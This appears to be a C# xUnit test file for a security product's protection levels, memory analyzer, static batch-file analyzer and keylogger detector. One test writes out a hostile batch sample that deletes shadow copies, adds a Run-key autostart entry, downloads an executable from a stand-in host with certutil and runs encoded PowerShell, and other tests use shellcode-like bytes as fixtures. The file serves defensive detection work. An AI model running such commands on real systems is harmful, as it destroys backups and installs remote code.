using Manticore.Core;
using Manticore.Core.Detection;
using Manticore.Core.Models;
using Manticore.Core.Settings;
using Manticore.Core.Signatures;
using Manticore.Realtime;
using Xunit;

namespace Manticore.Tests;

public class ProtectionUpgradeTests : IDisposable
{
    private readonly string _dir = Path.Combine(Path.GetTempPath(), "manticore-tests", Guid.NewGuid().ToString("N"));
    public ProtectionUpgradeTests() => Directory.CreateDirectory(_dir);
    public void Dispose() { try { Directory.Delete(_dir, true); } catch (IOException) { } }

    // ---- protection levels -------------------------------------------------

    [Theory]
    [InlineData("normal", ProtectionLevel.Normal)]
    [InlineData("silent", ProtectionLevel.Silent)]
    [InlineData("full", ProtectionLevel.Full)]
    [InlineData("FULL", ProtectionLevel.Full)]
    [InlineData(null, ProtectionLevel.Normal)]
    [InlineData("garbage", ProtectionLevel.Normal)]
    public void ProtectionLevel_ParsesKnownValues(string? value, ProtectionLevel expected)
    {
        Assert.Equal(expected, ProtectionLevelPolicy.Parse(value));
    }

    [Fact]
    public void Gate_NormalLevel_ContainsOnlyCritical()
    {
        var gate = new ProtectionLevelGate(() => ProtectionLevel.Normal);
        Assert.False(gate.AutomaticResponse);
        Assert.False(gate.SandboxAnalysis);
        Assert.False(gate.EdrAutoResponse);
        Assert.True(gate.ShouldAutoContain(ThreatSeverity.Critical));
        Assert.False(gate.ShouldAutoContain(ThreatSeverity.High));
    }

    [Fact]
    public void Gate_SilentLevel_ContainsHighAndUp()
    {
        var gate = new ProtectionLevelGate(() => ProtectionLevel.Silent);
        Assert.True(gate.AutomaticResponse);
        Assert.True(gate.ShouldAutoContain(ThreatSeverity.High));
        Assert.False(gate.ShouldAutoContain(ThreatSeverity.Medium));
        // silent mode keeps UI prompts away but does not enable the heavy sensors
        Assert.False(gate.SandboxAnalysis);
        Assert.False(gate.MemoryAnalysis);
    }

    [Fact]
    public void Gate_FullLevel_EnablesEverySensor()
    {
        var gate = new ProtectionLevelGate(() => ProtectionLevel.Full);
        Assert.True(gate.SandboxAnalysis);
        Assert.True(gate.MemoryAnalysis);
        Assert.True(gate.EdrAutoResponse);
        Assert.True(gate.RemovableScan);
        Assert.True(gate.DeepStaticAnalysis);
        Assert.True(gate.NetworkHardening);
        Assert.True(gate.ShouldAutoContainFromSandbox(ThreatSeverity.Medium));
    }

    [Fact]
    public void Settings_LevelRoundTrips()
    {
        var s = new ManticoreSettings { Level = ProtectionLevel.Silent };
        Assert.Equal("silent", s.ProtectionMode);
        Assert.Equal(ProtectionLevel.Silent, s.Level);
        s.Normalize();
        Assert.Equal("silent", s.ProtectionMode);
    }

    // ---- sandbox emulator --------------------------------------------------

    [Fact]
    public void Sandbox_RejectsNonPeAndCleanBuffer()
    {
        Assert.False(SandboxEmulator.Run(new byte[] { 1, 2, 3 }).IsMalicious);
        Assert.Equal("not a 32-bit PE", SandboxEmulator.Run(new byte[] { 1, 2, 3 }).StopReason);
    }

    // ---- memory analyzer ---------------------------------------------------

    [Fact]
    public void MemoryAnalyzer_CleanDump_HasNoAnomalies()
    {
        var dump = new byte[0x20000]; // zeros
        var report = MemoryAnalyzer.Analyze(dump, "clean");
        Assert.False(report.IsSuspicious);
        Assert.Equal(ThreatSeverity.Low, report.MaxSeverity);
    }

    [Fact]
    public void MemoryAnalyzer_DetectsInjectedPeImage()
    {
        var dump = new byte[0x8000];
        // a manually-mapped PE at offset 0x4000: MZ header + PE signature
        dump[0x4000] = (byte)'M';
        dump[0x4001] = (byte)'Z';
        dump[0x4002] = 0x90;
        dump[0x4003] = 0x00;
        dump[0x403C] = 0x10; // pe header at +0x10
        dump[0x4010] = (byte)'P';
        dump[0x4011] = (byte)'E';
        var report = MemoryAnalyzer.Analyze(dump, "hollowed");
        Assert.Contains(report.Anomalies, a => a.Kind == MemoryAnomalyKind.InjectedPayload);
        Assert.Equal(ThreatSeverity.Critical, report.MaxSeverity);
    }

    [Fact]
    public void MemoryAnalyzer_DetectsHeapSpray()
    {
        var dump = new byte[0x20000];
        var payload = new byte[] { 0x90, 0x90, 0xE8, 0x00, 0x00, 0x00, 0x00, 0x00,
                                   0x31, 0xC9, 0x64, 0x8B, 0x71, 0x30, 0x40, 0x00 };
        for (var off = 0x1000; off + 16 <= dump.Length; off += 0x1000)
            for (var page = 0; page < 0x1000; page += 16)
                Array.Copy(payload, 0, dump, off + page, 16);
        var report = MemoryAnalyzer.Analyze(dump, "sprayed");
        Assert.Contains(report.Anomalies, a => a.Kind == MemoryAnomalyKind.HeapSpray);
    }

    [Fact]
    public void MemoryAnalyzer_DetectsShellcodeOutsideModules()
    {
        var dump = new byte[0x8000];
        dump[0x5000] = 0xFC; dump[0x5001] = 0xE8; dump[0x5002] = 0x89;
        dump[0x5003] = 0x00; dump[0x5004] = 0x00; dump[0x5005] = 0x00;
        var report = MemoryAnalyzer.Analyze(dump, "shellcode");
        Assert.Contains(report.Anomalies, a => a.Kind == MemoryAnomalyKind.CodeOutsideModule);
    }

    [Fact]
    public void MemoryAnalyzer_DetectsAbnormalAddressing()
    {
        var dump = new byte[0x8000];
        // sprinkle 300 pointers far from the 0x00400000 base
        for (var i = 0; i < 300 * 4; i += 4)
        {
            dump[0x2000 + i] = 0x01;
            dump[0x2001 + i] = 0x00;
            dump[0x2002 + i] = 0xA0; // 0x0A000001-ish: far outside
            dump[0x2003 + i] = 0x0A;
        }
        var report = MemoryAnalyzer.Analyze(dump, "abnormal", baseAddress: 0x00400000);
        Assert.Contains(report.Anomalies, a => a.Kind == MemoryAnomalyKind.AbnormalPointer);
    }

    // ---- static deep analyzer (.bat / .exe) --------------------------------

    [Fact]
    public void DeepAnalyzer_FlagsMaliciousBatchFile()
    {
        var bat = string.Join("\r\n",
            "@echo off",
            "vssadmin delete shadows /all /quiet",
            "reg add HKLM\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run /v up /d C:\\x.exe",
            "certutil -urlcache -f https://evil.test/p.exe C:\\p.exe",
            "powershell -enc AAAA");
        var path = Path.Combine(_dir, "evil.bat");
        File.WriteAllBytes(path, System.Text.Encoding.ASCII.GetBytes(bat));

        Assert.True(StaticDeepAnalyzer.Handles(path));
        var analysis = StaticDeepAnalyzer.Analyze(path, System.Text.Encoding.ASCII.GetBytes(bat), runSandbox: false);
        Assert.True(analysis.Severity >= ThreatSeverity.High);
        Assert.Contains(analysis.Findings, f => f.Contains("shadow", StringComparison.OrdinalIgnoreCase));
        Assert.Contains(analysis.Findings, f => f.Contains("registry", StringComparison.OrdinalIgnoreCase));
    }

    [Fact]
    public void DeepAnalyzer_CleanBatchFile_PassesLow()
    {
        var bat = "@echo off\r\necho hello\r\nxcopy /y a.txt b.txt\r\n";
        var analysis = StaticDeepAnalyzer.Analyze("clean.bat", System.Text.Encoding.ASCII.GetBytes(bat), runSandbox: false);
        Assert.True(analysis.Severity < ThreatSeverity.High, $"unexpected severity {analysis.Severity}");
    }

    [Fact]
    public void DeepAnalyzer_FlagsNonPeWithExecutableExtension()
    {
        var bytes = System.Text.Encoding.ASCII.GetBytes("this is definitely not a portable executable");
        var analysis = StaticDeepAnalyzer.Analyze("fake.exe", bytes, runSandbox: false);
        Assert.True(analysis.Severity >= ThreatSeverity.Medium);
        Assert.Contains(analysis.Findings, f => f.Contains("not a valid PE"));
    }

    [Fact]
    public void DeepAnalyzer_HandlesOnlyRelevantExtensions()
    {
        Assert.True(StaticDeepAnalyzer.Handles("a.exe"));
        Assert.True(StaticDeepAnalyzer.Handles("a.BAT"));
        Assert.True(StaticDeepAnalyzer.Handles("a.ps1"));
        Assert.False(StaticDeepAnalyzer.Handles("a.txt"));
        Assert.False(StaticDeepAnalyzer.Handles("a.pdf"));
    }

    // ---- keylogger detector (static import view) ---------------------------

    [Fact]
    public void KeyloggerDetector_FlagsHookApiImports()
    {
        var fake = System.Text.Encoding.ASCII.GetBytes(
            "SetWindowsHookExW GetAsyncKeyState GetKeyState HttpSendRequest InternetOpen");
        var findings = KeyloggerDetector.InspectImageImports(fake);
        Assert.NotEmpty(findings);
        Assert.Equal(ThreatSeverity.High, findings[0].Severity);
    }

    [Fact]
    public void KeyloggerDetector_CleanImage_Quiet()
    {
        var fake = System.Text.Encoding.ASCII.GetBytes("MessageBoxW CreateFileW ReadFile");
        Assert.Empty(KeyloggerDetector.InspectImageImports(fake));
    }

    // ---- settings round-trip through the real store ------------------------

    [Fact]
    public void SettingsStore_PersistsProtectionLevel()
    {
        var path = Path.Combine(_dir, "settings.json");
        var s = new ManticoreSettings { Level = ProtectionLevel.Full, UsbScanEnabled = false };
        SettingsStore.Save(path, s);
        var loaded = SettingsStore.Load(path);
        Assert.Equal(ProtectionLevel.Full, loaded.Level);
        Assert.False(loaded.UsbScanEnabled);
    }
}
